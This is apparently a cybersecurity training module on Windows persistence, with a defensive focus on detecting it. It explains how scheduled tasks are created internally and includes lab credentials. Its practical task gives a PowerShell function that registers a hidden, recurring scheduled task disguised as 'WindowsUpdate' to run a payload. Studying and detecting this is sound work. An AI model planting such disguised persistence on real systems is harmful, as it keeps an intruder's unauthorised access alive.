<!-- htb-academy-module: 339 -->

# Introduction to Persistence

To understand `persistence`, we need to think from an attacker's perspective. Let’s say an attacker invests a lot of effort in gaining access to an organization’s environment. After conducting reconnaissance, delivering a successful phishing campaign, exploiting a vulnerability, and moving through the network, the attacker finally establishes a working session on a compromised system. Now suddenly, that access disappears! Perhaps the system reboots, a process terminates, or maybe the network connection drops. With the session gone, the attacker may lose the ability to continue their operation.

This is why persistence is a critical component of real-world adversary operations. Persistence is the set of techniques an adversary uses to `maintain long-term access to a compromised system` after the initial intrusion. In real-world attacks, persistence is a core operational requirement, not an optional step. Without persistence, attackers risk losing access due to system reboots, user logoffs, credential changes, or remediation efforts.

## Windows Boot & Logon Sequence

To understand persistence techniques effectively, it's good to first understand the "checkpoints" Windows passes through before it ever shows us a desktop. Every step from the moment we hit the power button is a potential opportunity for attackers to add malicious code.

![Diagram showing windows boot cycle](images/module-339-006.png)

The Windows startup sequence is a goldmine for persistence. Attackers look for gaps in the initialization process from early kernel loads to final user logon to put their code. While hitting the boot sequence early offers the most 'sticky' access, it’s a high-stakes move. It requires more sophisticated exploits and is far more likely to trigger a system crash or an EDR alert if it isn't perfect. Unlike the initial-access phase, which can be hit-or-miss, persistence mechanisms are chosen for their reliability and low profile. Attackers are picky when selecting the persistence mechanisms based on the target environment, the privilege level obtained, and the chances of detection. In many advanced intrusions, persistence is established within minutes of gaining access, often before any malicious activity begins.

## When is Persistence established?

Persistence is not limited to a single stage of the attack lifecycle. Instead, attackers may:

- Establish persistence immediately after initial compromise.
- Upgrade persistence after privilege escalation.
- Deploy persistence on multiple systems during lateral movement.
- Maintain persistence throughout the entire intrusion.

In the following diagram related to a cyber attack life cycle, we can notice the two most relevant stages where attackers take care of persistence, i.e., `Establish Foothold` and `Maintain Presence`. After the attacker gains initial access to a system, they need a reliable way to keep access even if the current session is lost.

![Diagram showing attack life cycle](images/module-339-005.png)

Source: [Targeted attack life cycle](https://cloud.google.com/security/resources/insights/targeted-attack-lifecycle) from Google Cloud.

In the stage `Establish Foothold`, attackers usually deploy initial persistence mechanisms, such as:

- Creating Scheduled Tasks
- Installing Windows Services
- Adding Registry Run keys
- Dropping startup scripts
- Deploying backdoors

The goal is to ensure the attacker can return to the compromised system later. 

Once attackers have a foothold, they focus on long-term persistence to survive reboots, logoffs, credential resets, and partial incident response. At this stage (`Maintain Presence`), attackers may:

- Create multiple persistence mechanisms
- Use stealthier techniques
- Deploy persistence on multiple machines

Some of the examples include:

- Hidden scheduled tasks
- Service-based persistence
- WMI event subscriptions
- COM hijacking
- Persistence via administrative tools

Gaining initial access to a network is difficult, but maintaining that access is often easier. This is because adversaries frequently rely on existing persistence mechanisms, and most of the time they work fine. The goal here is to remain inside the environment for weeks or months without detection. In security terms, this extended presence is known as `dwell time`, which is the period between the initial compromise and when the attacker is finally detected. Effective persistence enables longer dwell times, giving the adversary more opportunity to move laterally, collect information, and accomplish their objectives.

## Persistence techniques used in Real-world attacks

In real-world attacks, adversaries design persistence to survive system reboots, blend in with legitimate administrative activity, and avoid creating new or obvious binaries. The choice of persistence technique reflects a trade-off between stealth, reliability, and operational flexibility. 


### Persistence using Registry Run keys

An example of real-world attacks where attackers have established persistence using Registry Run keys is [Storm-1811](https://attack.mitre.org/groups/G1046/) which is a financially-motivated entity linked to `Black Basta` ransomware deployment. It has created Windows Registry Run keys that run multiple batch scripts to establish persistence on victim devices. 

![Screenshot showing registry run key used as persistence](images/module-339-004.png)

The script shown in the screenshot above establishes persistence via run key entries in the Windows Registry. These run keys refer to some additional batch scripts that are created at run time and each batch script tries to establish a reverse shell connection to the specified C2 server.

Another example is [PUBLOAD](http://attack.mitre.org/software/S1228), which adds Registry Run keys to achieve persistence under `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`. The screenshot below shows PUBLOAD copying all components to its install path and creating an autorun registry entry and a scheduled task.  

![Screenshot showing registry run key used as persistence](images/module-339-003.png)

PUBLOAD is used by Earth Preta ([Mustang Panda](https://attack.mitre.org/groups/G0129/)), a known APT group that has spread it via a variant of the worm [HIUPAN](https://attack.mitre.org/software/S1230/). Instead of putting its files in a suspicious place, HIUPAN picks a folder (`C:\ProgramData\Intel\_`) that looks official, so users/admins won't delete it. This is because most users see the word "Intel" and assume it might contain critical system files for their processor. It also copies extra files (the PUBLOAD set) to make the folder look like a legitimate software installation. It always needs a way to restart itself when the computer is restarted. It does this by adding a note to Windows' "To-Do List", i.e., Run Key: `[HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]` with the name `UsbConfig = C:\ProgramData\Intel\_\UsbConfig.exe`. So every time the user logs in, Windows looks at this list and says, "Oh, I'm supposed to run UsbConfig.exe," effectively starting the malware automatically. It also ensures that "Hidden Files" stay hidden and that "File Extensions" (like .exe) are invisible. Even if the user tries to turn these settings back on, HIUPAN checks them each time it runs and changes them back to hidden.

### Persistence using Scheduled Tasks

Attackers can create a Windows Scheduled Task that automatically executes a program or script at specific times or when certain events occur. This allows the malicious code to run repeatedly without manual intervention. One example is the [Apostle](https://attack.mitre.org/software/S1133/) malware, which was originally a wiper but later turned into fully functional ransomware. Apostle achieves persistence by creating a Windows scheduled task named `MicrosoftCrashHandlerUAC`, using the `AddToStartup()` function. 

![Image showing Apostle achieving persistence by creating a Windows scheduled task](images/module-339-002.png)

Source: [FROM WIPER TO RANSOMWARE](https://assets.sentinelone.com/sentinellabs/evol-agrius) from SentinelOne.


### Persistence using Windows Services

Attackers may install or modify a Windows service so that a malicious program starts automatically when the system boots. Since services are designed to run in the background and often operate with high privileges, they provide a reliable way for attackers to maintain long-term access to a compromised system. The same threat actor that used the [Apostle](https://attack.mitre.org/software/S1133/) malware also deployed a Windows service to achieve persistence using the name `IPsec Helper`. This service runs a custom .NET malware, which was used to exfiltrate data or deploy additional malware.

If we look at the list of existing legitimate Windows services (using `services.msc`), we can see two services with names similar to those used by Apostle. Attackers often establish persistence by creating Scheduled Tasks or Windows Services that `mimic legitimate Microsoft components`. By using similar names and descriptions, the malicious entries blend into normal system activity and are less likely to be noticed by administrators. 

![Image showing list of existing Windows services](images/module-339-001.png)


## Module VMs

This module includes two virtual machines running Windows Server 2022. One of the VMs is domain controller in a domain environment (`corp.local`), and another VM is domain-joined. The users and credentials for each machine are listed below. 

|Machine|Version|Credentials|
|-|-|-|
|`ACADEMY-PTCA-DC01`|	Windows Server 2022	|CORP\Administrator:Passw0rd!|
|`ACADEMY-PTCA-PC01`|	Windows Server 2022	|CORP\Administrator:Passw0rd!|

Each machine includes all the tools required to follow along with each section, especially for analysis, traffic capture, reverse engineering, and debugging tasks. The machines therefore, include tools such as Wireshark, IDA Free, WinDbg, Process Hacker, and others. 


<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **Payloads**: `C:\Payload\*`
- **Procmon Dumps**: `C:\Users\Administrator\Desktop\procmon_dumps\*.PML`
- **Practical Task Files**:`C:\Users\Administrator\Desktop\practical\*`
- **Zeek Files**: `C:\Users\Administrator\Desktop\zeek`
- **Scheduled Task Wireshark Capture**: `C:\Users\Administrator\Desktop\Scheduled Task Lateral Movement\*`
- **SysinternalsSuite**: `C:\Users\Administrator\Desktop\SysinternalsSuite`
- **Disassembled Files**: `C:\Users\Administrator\Desktop\reverse\*`

## Splunk Instances

Both the machines include a dedicated Splunk instance. The Splunk instance can be started simply by running the following command:

```shell
C:\> "C:\Program Files\Splunk\bin\splunk.exe" start
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>. for which inbound and outbound traffic is allowed. You can then access the Splunk web interface from your browser outside of the RDP session at <code>http://10.XX.XX.XX:8000/en-US/app/search/</code>.</p>
    </div>
</div>

Splunk will allow you to test the presented detection rules and to investigate and aggregate all collected data.

![](images/module-339-007.png)


# Scheduled Tasks Creation Internals

Adversaries may abuse the task scheduling functionality to facilitate initial or recurring execution of malicious code. Utilities exist in all major operating systems for scheduling programs or scripts to run at a specified date and time. A task can also be scheduled on a remote system, provided the proper authentication is met (e.g., RPC and file and printer sharing in Windows environments). Scheduling a task on a remote system may require being a member of the Administrators group or another privileged group on that system.

Scheduled tasks consist of four main [parts](https://learn.microsoft.com/en-us/windows/win32/taskschd/tasks) - triggers, actions, principals, and settings. 

![Diagram showing parts of scheduled task, i.e., triggers, actions, principals and settings.](images/module-339-008.png)


- `Triggers`: Task Scheduler uses event or time-based triggers to know when to start a task. Each task can specify one or more triggers to start the task.
- `Actions`: These are the actions, the actual work, that is performed by the task. Every task can specify one or more actions to complete its work.
- `Principals`: Principals define the security context in which the task is run. For example, a principal might define a specific user or user group that can run the task.
- `Settings`: These are the settings that the Task Scheduler uses to run the task with respect to conditions that are external to the task itself. For example, these settings can specify the priority of the task with respect to other tasks, whether multiple instances of the task can be run, how the task is handled when the computer is in an idle condition, and other conditions.

It is important to know different approaches/tools that can be used to perform the attack, to ensure there are no false negatives. Some of the common ways to create scheduled tasks are as follows:

- schtasks.exe
- at.exe (deprecated beginning in Windows 8)
- Register-ScheduledTask
- Task Scheduler (mmc.exe, taskschd.msc)
- Remote Task creation



<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>It is good to practice the tasks in the target (VM) to get more comprehensive grasp of the topics presented. Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-DC01</code> using the provided credentials.
</p>
    </div>
</div>


## Schtasks.exe execution

Schtasks.exe enables an Administrator to create, delete, query, change, run, and end scheduled tasks on a local or remote computer.


```shell
C:\> schtasks /create /?

SCHTASKS /Create [/S system [/U username [/P [password]]]]
    [/RU username [/RP password]] /SC schedule [/MO modifier] [/D day]
    [/M months] [/I idletime] /TN taskname /TR taskrun [/ST starttime]
    [/RI interval] [ {/ET endtime | /DU duration} [/K] [/XML xmlfile] [/V1]]
    [/SD startdate] [/ED enddate] [/IT | /NP] [/Z] [/F] [/HRESULT] [/?]

Description:
    Enables an administrator to create scheduled tasks on a local or
    remote system.

Parameter List:
    /S   system        Specifies the remote system to connect to. If omitted
                       the system parameter defaults to the local system.

    /U   username      Specifies the user context under which SchTasks.exe
                       should execute.

    /P   [password]    Specifies the password for the given user context.
                       Prompts for input if omitted.

    /RU  username      Specifies the "run as" user account (user context)
                       under which the task runs. For the system account,
                       valid values are "", "NT AUTHORITY\SYSTEM"
                       or "SYSTEM".
                       For v2 tasks, "NT AUTHORITY\LOCALSERVICE" and
                       "NT AUTHORITY\NETWORKSERVICE" are also available as well
                       as the well known SIDs for all three.

    /RP  [password]    Specifies the password for the "run as" user.
                       To prompt for the password, the value must be either
                       "*" or none. This password is ignored for the
                       system account. Must be combined with either /RU or
                       /XML switch.

    /SC   schedule     Specifies the schedule frequency.
                       Valid schedule types: MINUTE, HOURLY, DAILY, WEEKLY,
                       MONTHLY, ONCE, ONSTART, ONLOGON, ONIDLE, ONEVENT.

<SNIP>

Modifiers: Valid values for the /MO switch per schedule type:
    MINUTE:  1 - 1439 minutes.
    HOURLY:  1 - 23 hours.
    DAILY:   1 - 365 days.
    WEEKLY:  weeks 1 - 52.
    ONCE:    No modifiers.
    ONSTART: No modifiers.
    ONLOGON: No modifiers.
    ONIDLE:  No modifiers.
    MONTHLY: 1 - 12, or
             FIRST, SECOND, THIRD, FOURTH, LAST, LASTDAY.

    ONEVENT:  XPath event query string.
Examples:
    ==> Creates a scheduled task "doc" on the remote machine "ABC"
        which runs notepad.exe every hour under user "runasuser".

        SCHTASKS /Create /S ABC /U user /P password /RU runasuser
                 /RP runaspassword /SC HOURLY /TN doc /TR notepad

<SNIP>

```



We can use the following command to create a scheduled task to run `calc.exe` called `Schtasks run calc`, which will be executed once on the specified date (`11/19/2025`) and time (`17:35`) using Command Prompt: 

```shell
C:\> schtasks /create /tn "Schtasks run calc" /tr "cmd /c calc.exe" /sc once /sd 11/19/2025 /st 17:35
```

The output shows that the scheduled task was successfully created.

```shell
C:\> schtasks /create /tn "Schtasks run calc" /tr "cmd /c calc.exe" /sc once /sd 11/19/2025 /st 17:35

SUCCESS: The scheduled task "Schtasks run calc" has successfully been created.

```

We can use [Process Monitor](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon), known as `ProcMon`, to get insights into Windows system activity, including registry key additions, process startups, etc. ProcMon logs many events, so additional filtering can help narrow our search. We will search for events where the process name is `schtasks.exe`.


![Procmon logs showing events for the process name schtasks.exe](images/module-339-024.png)

After loading the initial libraries, we can observe interaction with the CLSID `0f87369f-a4e5-4cfc-bd3e-73e6154572dd` registry keys; this CLSID corresponds to the ITaskService COM [interface](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/nn-taskschd-itaskservice). 

![Procmon logs showing registry events for the process name schtasks.exe](images/module-339-023.png)

ITaskService’s InprocServer32 registry key references `C:\Windows\System32\taskschd.dll`. 

`Taskschd.dll` is a client-side DLL used to interact with the Task Scheduler COM interface to enumerate registered tasks, register new tasks, or manually start/stop a task.

![Registry editor showing ITaskService’s InprocServer32 registry key](images/module-339-022.png)

If we examine the `Process Tree`, we will notice that the scheduled `calc.exe` was spawned by `svchost.exe -k netsvcs -p (320)`. 

![Screenshot showing Process Tree indicating that scheduled calc.exe was spawned by svchost.exe](images/module-339-021.png)

The `svchost -k netsvcs` process hosts the `Schedule` Service besides many other services. 

![Screenshot showing Process Tree indicating that scheduled calc.exe was spawned by svchost.exe](images/module-339-020.png)

So it means that the Task Schedule service is implemented in `Schedsvc.dll`.

![Screenshot showing Process Tree indicating that scheduled calc.exe was spawned by svchost.exe](images/module-339-019.png)

Once the `Schedule` Service receives an RPC request from `taskschd.dll`, `svchost.exe` starts creating `TaskCache` registry entries for our scheduled task located under:
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache`

![Screenshot showing Procmon events indicating the registry key creation](images/module-339-018.png)

Scheduled tasks have three main subkeys: `Tree`, `Tasks`, and one of `Plain`/`Maintenance`/`Logon`/`Boot` (depending on the trigger condition).

The subkey `Tree` contains all registered scheduled tasks, with the task name used as the key. Each key has:

- `Id` - unique identifier of the task.  
- `Index` - type of the task, either Boot Task (0x1), Logon Task (0x2), or Plain Task/Maintenance Task (0x3).  
- `SD` -  security descriptor of the task.

![Screenshot showing subkeys for the scheduled task in the registry editor](images/module-339-017.png)

The subkey `Tasks` stores detailed task data, including Path, Actions, and Triggers, using their respective GUIDs.

![Screenshot showing registry editor view for scheduled tasks using their GUIDs](images/module-339-016.png)

Another cool feature of ProcMon is that it records the process stack for each event. This is extremely helpful in case we need to analyze how schedule service internal functions work.

![Screenshot showing Procmon's process stack feature](images/module-339-015.png)

Then `svchost.exe` creates a task configuration file in the `C:\Windows\System32\Tasks` path. This folder is also known as the task store shadow copy and is maintained for compatibility reasons.

![Procmon logs showing registry events for the process name svchost.exe](images/module-339-014.png)

When a task is registered in the registry and the Tasks folder, the `Schedule` service also registers `TriggerConsumer` using the `UBPM.dll` library. UBPM is responsible for task starts/stops, manages their actions and triggers, and is also hosted by the `Schedule` service.

![Procmon logs and process stack showing UBPM.dll related API calls](images/module-339-013.png)

Let’s examine the `calc.exe` task execution. We can find the process creation event created by looking for the process `svchost.exe -k netsvcs -p`.

![Procmon logs showing creation of cmd from svchost.exe](images/module-339-012.png)

The `CreateProcessInternalW` WINAPI was triggered by `UBPM.dll`. 

![Process stack showing CreateProcessInternalW WINAPI call](images/module-339-011.png)

In previous versions of Windows, `taskeng.exe` was used to execute scheduled tasks.

![Screenshot showing taskeng.exe was used to execute scheduled tasks](images/module-339-010.png)


## Summary

To summarize the scheduled task creation process:


1. `Task Creation Phase (Using schtasks.exe)`: 
    - schtasks.exe loads taskschd.dll and uses the Task Scheduler COM API.
    - A RPC request is sent to the Task Scheduler service (COM interface schedsvc.dll) running inside svchost.exe.

2. `Service-Side Processing (schedsvc.dll)`: 
    Once the request reaches the service, the service (schedsvc.dll) performs the following:
    - Validates the task definition.
    - Creates TaskCache registry entries located under:
        - ```HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache```
    - Writes the task XML file under:
        - ```C:\Windows\System32\Tasks\```
3. `Trigger Registration`: 
    - The service (schedsvc.dll) registers the task and its triggers with the appropriate execution subsystem. If the task has an event-based trigger, it integrates with eventing infrastructure, EventAggregation.dll, and UBPM (User-Mode Background Process Manager). 
4. `Task Execution Phase (Trigger Fires)`:
    - Once the scheduled task trigger conditions are met: 
        - The Task Scheduler service svchost (or UBPM.dll for event-based triggers) executes the task action (in our case, cmd process execution).

![Diagram showing scheduled task creation process](images/module-339-009.png)

## Practical Task

In this practical task, we'll create a scheduled task using `schtasks.exe` by providing the details in an XML file. And then analyse everything during task creation as shown in this section.

```shell
C:\> schtasks /create /tn "\Microsoft\Windows\Customer Experience Improvement Program\MS-Consolidator" /XML "C:\Users\Administrator\Desktop\practical\schtasks\MS-Consolidator.xml" /f
```

Your analysis should also cover going through Sysmon event logs, such as Event ID 1 for process creation, then Event ID 7 : Image Loading showing DLL load for taskschd.dll, and then the various registry events for setting SD, Id, Index, author, location details, and so on. Based on the analysis, you need to answer the questions asked at the end of the section.


# Register a Scheduled Task Using PowerShell


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0"><strong>Note: </strong>To practice the tasks in the target (VM), let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". Then, let's RDP into the Target IP for <code>ACADEMY-PTCA-DC01</code> using the provided credentials.
</p>
    </div>
</div>


## Register-ScheduledTask

The [Register-ScheduledTask](https://learn.microsoft.com/en-us/powershell/module/scheduledtasks/register-scheduledtask?view=windowsserver2022-ps) is a PowerShell cmdlet used to register a task definition in the Windows Task Scheduler on a local computer. It typically requires a task name, an action (`what to run`), and a trigger (`when to run`), with the action and trigger often defined first using [New-ScheduledTaskAction](https://learn.microsoft.com/en-us/powershell/module/scheduledtasks/new-scheduledtaskaction?view=windowsserver2025-ps) and [New-ScheduledTaskTrigger](https://learn.microsoft.com/en-us/powershell/module/scheduledtasks/new-scheduledtasktrigger?view=windowsserver2025-ps).

The task may run:

- At user logon
- At system startup
- At a specific time
- On a trigger event

Here's an example of creating a scheduled task using PowerShell, where we have specified the task name, task action, and task trigger condition, similar to `schtasks.exe`.

```powershell
PS C:\> $action = New-ScheduledTaskAction -Execute "Calc.exe"
PS C:\> $trigger = New-ScheduledTaskTrigger -Daily -At '1:08 PM'
PS C:\> $settings = New-ScheduledTaskSettingsSet
PS C:\> $task = New-ScheduledTask -Action $action -Trigger $trigger -Settings $settings
PS C:\> Register-ScheduledTask "Calc ScheduledTask" -InputObject $task
```

With Process Monitor, we can quickly find PowerShell process executions.

![Process Monitor output showing a summary](images/module-339-026.png)

It generates a lot of events, as seen in Process Monitor. 

![Process Monitor events after powershell execution](images/module-339-025.png)

Going through all recorded events can be time-consuming, so let's try a static analysis approach instead.

The `Register-ScheduledTask` cmdlet is part of the PowerShell module [ScheduledTasks](https://learn.microsoft.com/en-us/powershell/module/scheduledtasks), and the module definition files are located in the `C:\Windows\System32\WindowsPowerShell\v1.0\Modules\ScheduledTasks` folder.


```powershell
PS C:\> ls C:\Windows\system32\WindowsPowerShell\v1.0\Modules\ScheduledTasks\


    Directory: C:\Windows\system32\WindowsPowerShell\v1.0\Modules\ScheduledTasks


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----          5/8/2021   1:13 AM           2232 MSFT_ScheduledTask.format.ps1xml
-a----          5/8/2021   1:13 AM           8860 MSFT_ScheduledTask.types.ps1xml
-a----          5/8/2021   1:13 AM           3225 MSFT_ScheduledTask_v1.0.cdxml
-a----          5/8/2021   1:13 AM          18135 PS_ClusteredScheduledTask_v1.0.cdxml
-a----          5/8/2021   1:13 AM           3151 PS_ScheduledTask.types.ps1xml
-a----          5/8/2021   1:13 AM          61794 PS_ScheduledTask_v1.0.cdxml
-a----          5/8/2021   1:13 AM           1897 ScheduledTasks.psd1


PS C:\>
```

According to Microsoft, the `.cdxml` file defines the mapping between PowerShell cmdlets and [CIM class](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/wmi_v2/cim-class-overview) operations or methods. PowerShell cmdlet developers use CDXML files to define cmdlets that call a CIM Object Manager (CIMOM) server (such as WMI in Windows) to manage the server.

In the `ScheduledTasks` folder, we have two `CDXML` files: `PS_ScheduledTask_v1.0.cdxml` and `MSFT_ScheduledTask_v1.0.cdxml`. Looking into the `PS_ScheduledTask_v1.0.cdxml` file, we can find the WMI class name `PS_ScheduledTask` within the `Root/Microsoft/Windows/TaskScheduler` namespace. 


```xml
<?xml version="1.0" encoding="utf-8"?>
<PowerShellMetadata xmlns="http://schemas.microsoft.com/cmdlets-over-objects/2009/11">
  <Class ClassName="Root/Microsoft/Windows/TaskScheduler/PS_ScheduledTask" ClassVersion="1.0">
    <Version>1.0</Version>
    <DefaultNoun>ScheduledTask</DefaultNoun>
    <StaticCmdlets>
      <Cmdlet>
        <CmdletMetadata Verb="Disable" />
        <Method MethodName="DisableByName" CmdletParameterSet="Name">
          <ReturnValue>
            <Type PSType="System.Int32" />
            <CmdletOutputMetadata>
              <ErrorCode />
            </CmdletOutputMetadata>
          </ReturnValue>
          <Parameters>
            <Parameter ParameterName="TaskName">
              <Type PSType="System.String" />
              <CmdletParameterMetadata IsMandatory="true" Position="0">
                <ValidateNotNull />
                <ValidateNotNullOrEmpty />
              </CmdletParameterMetadata>
            </Parameter>
            <Parameter ParameterName="TaskPath">
              <Type PSType="System.String" />
              <CmdletParameterMetadata Position="1">
                <ValidateNotNull />
                <ValidateNotNullOrEmpty />
              </CmdletParameterMetadata>
            </Parameter>
            
            ...SNIP...

            </Parameter>
          </Parameters>
        </Method>
      </Cmdlet>
    </StaticCmdlets>
  </Class>
</PowerShellMetadata>
```

We can use the [Get-CimInstance](https://learn.microsoft.com/en-us/powershell/module/cimcmdlets/get-ciminstance?view=powershell-7.5) PowerShell cmdlet to get the Task Scheduler WMI provider.

```powershell
PS C:\> Get-CimInstance -Namespace Root/Microsoft/Windows/TaskScheduler -ClassName __PROVIDER
```

There is only one provider, `ScheduledTaskProv`, with the CLSID `{E23A07D1-1E89-4B22-8411-051B40A0A357}`.

```powershell

PS C:\> Get-CimInstance -Namespace Root/Microsoft/Windows/TaskScheduler -ClassName __PROVIDER


Name                          : ScheduledTaskProv
ClientLoadableCLSID           :
CLSID                         : {E23A07D1-1E89-4B22-8411-051B40A0A357}
Concurrency                   :
DefaultMachineName            :
Enabled                       :
HostingModel                  : NetworkServiceHost
ImpersonationLevel            : 1
InitializationReentrancy      : 0
InitializationTimeoutInterval :
InitializeAsAdminFirst        :
OperationTimeoutInterval      :
PerLocaleInitialization       : False
PerUserInitialization         : False
Pure                          : True
SecurityDescriptor            :
SupportsExplicitShutdown      :
SupportsExtendedStatus        :
SupportsQuotas                :
SupportsSendStatus            :
SupportsShutdown              :
SupportsThrottling            :
UnloadTimeout                 :
Version                       : 1073741825
PSComputerName                :



PS C:\>
```


With the CLSID, we can find the relevant WMI provider DLL, `schedprov.dll`.

![Registry editor showing schedprov.dll](images/module-339-029.png)

If we start digging into `schedprov.dll` internals related to Scheduled Task registration functions, we will find usage of [CoCreateInstance](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance) to connect to the Scheduler Service COM interface, which corresponds to `taskschd.dll`. `taskschd.dll` is a client-side DLL used to interact with the Task Scheduler COM interface to enumerate registered tasks, register new tasks, or manually start/stop a task.

![image showing disassembled version of CoCreateInstance function](images/module-339-028.png)

Going back to Process Monitor, we can confirm that `wmiprvse.exe` was loading both DLLs, `schedprov.dll` and `taskschd.dll`.

![image showing process monitor output with wmiprvse.exe events](images/module-339-027.png)

## Direct COM Scheduled Task

It is possible to connect to the Scheduled Service COM interface and create a Scheduled task directly from PowerShell.

```powershell
PS C:\> $scheduler = New-Object -ComObject Schedule.Service
PS C:\> $scheduler.Connect()
PS C:\> $root = $scheduler.GetFolder("")
PS C:\> $TaskDefinition = $scheduler.NewTask(0)
PS C:\> $TaskDefinition.RegistrationInfo.Description = "Description"
PS C:\> $TaskDefinition.Settings.Enabled = $true
PS C:\> $TaskDefinition.Settings.AllowDemandStart = $true
PS C:\> $Triggers = $TaskDefinition.Triggers
PS C:\> $Trigger = $Triggers.Create(9)
PS C:\> $Action = $TaskDefinition.Actions.Create(0)
PS C:\> $Action.Path = "calc.exe"
PS C:\> $scheduler.GetFolder("").RegisterTaskDefinition("Direct COM Scheduled Calc.exe",$TaskDefinition,6,$null,$null,3)
```

A scheduled task can be created directly from PowerShell.


```powershell
PS C:\> $scheduler.GetFolder("").RegisterTaskDefinition("Direct COM Scheduled Calc.exe",$TaskDefinition,6,$null,$null,3)


Name               : Direct COM Scheduled Calc.exe
Path               : \Direct COM Scheduled Calc.exe
State              : 3
Enabled            : True
LastRunTime        : 11/30/1999 12:00:00 AM
LastTaskResult     : 267011
NumberOfMissedRuns : 0
NextRunTime        : 12/30/1899 12:00:00 AM
Definition         : System.__ComObject
Xml                : <?xml version="1.0" encoding="UTF-16"?>
                     <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
                       <RegistrationInfo>
                         <Description>Description</Description>
                         <URI>\Direct COM Scheduled Calc.exe</URI>
                       </RegistrationInfo>
                       <Principals>
                         <Principal id="Author">
                           <UserId>S-1-5-21-1635562852-2158749973-1976742013-500</UserId>
                           <LogonType>InteractiveToken</LogonType>
                         </Principal>
                       </Principals>
                       <Settings>
                         <DisallowStartIfOnBatteries>true</DisallowStartIfOnBatteries>
                         <StopIfGoingOnBatteries>true</StopIfGoingOnBatteries>
                         <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
                         <IdleSettings>
                           <Duration>PT10M</Duration>
                           <WaitTimeout>PT1H</WaitTimeout>
                           <StopOnIdleEnd>true</StopOnIdleEnd>
                           <RestartOnIdle>false</RestartOnIdle>
                         </IdleSettings>
                       </Settings>
                       <Triggers>
                         <LogonTrigger />
                       </Triggers>
                       <Actions Context="Author">
                         <Exec>
                           <Command>calc.exe</Command>
                         </Exec>
                       </Actions>
                     </Task>



PS C:\>
```


In this case, `taskschd.dll` will be loaded by the PowerShell process.

![image showing Process Monitor events for taskschd.dll loading](images/module-339-032.png)

From svchost's perspective, we can see the same behavior as during schtasks execution. First, svchost loaded `schedsvc.dll`, then task-related registry creation and file creation events occurred. After the registry and file creation, the Ubpm trigger was registered in the same way as with schtasks.

![image showing Process Monitor events](images/module-339-031.png)

## Summary

To summarize scheduled task creation with PowerShell:

- The Register-ScheduledTask cmdlet uses the WMI provider ScheduledTaskProv (`schedprov.dll`) to connect to the Scheduler Service COM interface (`taskschd.dll`) using CoCreateInstance. Both libraries are loaded by the `wmiprvse.exe` process.
- Directly initializing the Schedule.Service COM object from PowerShell will result in loading `taskschd.dll` into the PowerShell process.
- The loaded `taskschd.dll` makes an RPC request to the `svchost.exe` (`schedsvc.dll`) process in the same way as with schtasks.
- Task-related registry creation, file creation, and UbpmTriggerConsumer registration also occur in the same way.


![image showing Process Monitor events](images/module-339-030.png)

## Practical Task

In this lab, we'll create a scheduled task with various triggers. A scheduled task is a powerful technique for persistence and can run with SYSTEM privileges, allowing the user to control execution timing.

Here is a PowerShell function that we can use to create a scheduled task:

```powershell
function New-SchTask {
    param(
        [Parameter(Mandatory=$true)]
        [string]$TaskName,

        [Parameter(Mandatory=$true)]
        [string]$PayloadPath
    )

    $TaskXML = @"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <Triggers>
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>

    <TimeTrigger>
      <StartBoundary>$(Get-Date -Format "yyyy-MM-ddTHH:mm:ss")</StartBoundary>
      <Enabled>true</Enabled>
      <Repetition>
        <Interval>PT1H</Interval>
      </Repetition>
    </TimeTrigger>

    <IdleTrigger>
      <Enabled>true</Enabled>
    </IdleTrigger>
  </Triggers>

  <Principals>
    <Principal id="Author">
      <RunLevel>LeastPrivilege</RunLevel>
      <LogonType>InteractiveToken</LogonType>
    </Principal>
  </Principals>

  <Settings>
    <Hidden>true</Hidden>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
  </Settings>

  <Actions Context="Author">
    <Exec>
      <Command>$PayloadPath</Command>
    </Exec>
  </Actions>
</Task>
"@

    try {

        $TempXML = "$env:TEMP\$TaskName.xml"
        $TaskXML | Out-File -FilePath $TempXML -Encoding Unicode

        Register-ScheduledTask `
            -TaskName $TaskName `
            -Xml (Get-Content $TempXML | Out-String) `
            -Force | Out-Null

        Write-Host "[+] Scheduled Task created: $TaskName"
        Write-Host "[+] Triggers: Logon + Hourly + Idle"

        return @{
            method = "scheduled_task"
            remove_command = "Unregister-ScheduledTask -TaskName '$TaskName' -Confirm:`$false"
        }

    } catch {
        Write-Host "[-] Failed to create scheduled task: $_"
    }
}
```

Save it to a file, `Create-ScheduledTask.ps1`. Let's run it in a PowerShell session:

```powershell
PS C:\> . .\Create-ScheduledTask.ps1
```

Let's now call the function with the task name and the path to the payload.

```powershell
PS C:\> New-SchTask -TaskName "WindowsUpdate" -PayloadPath "C:\ProgramData\Microsoft\Windows\update.exe"
```

The task is to analyze everything during task creation, as shown in this section, and also to go through the Windows event logs and answer the questions asked at the end of the section based on your analysis.


# COM-Based Scheduled Task Persistence

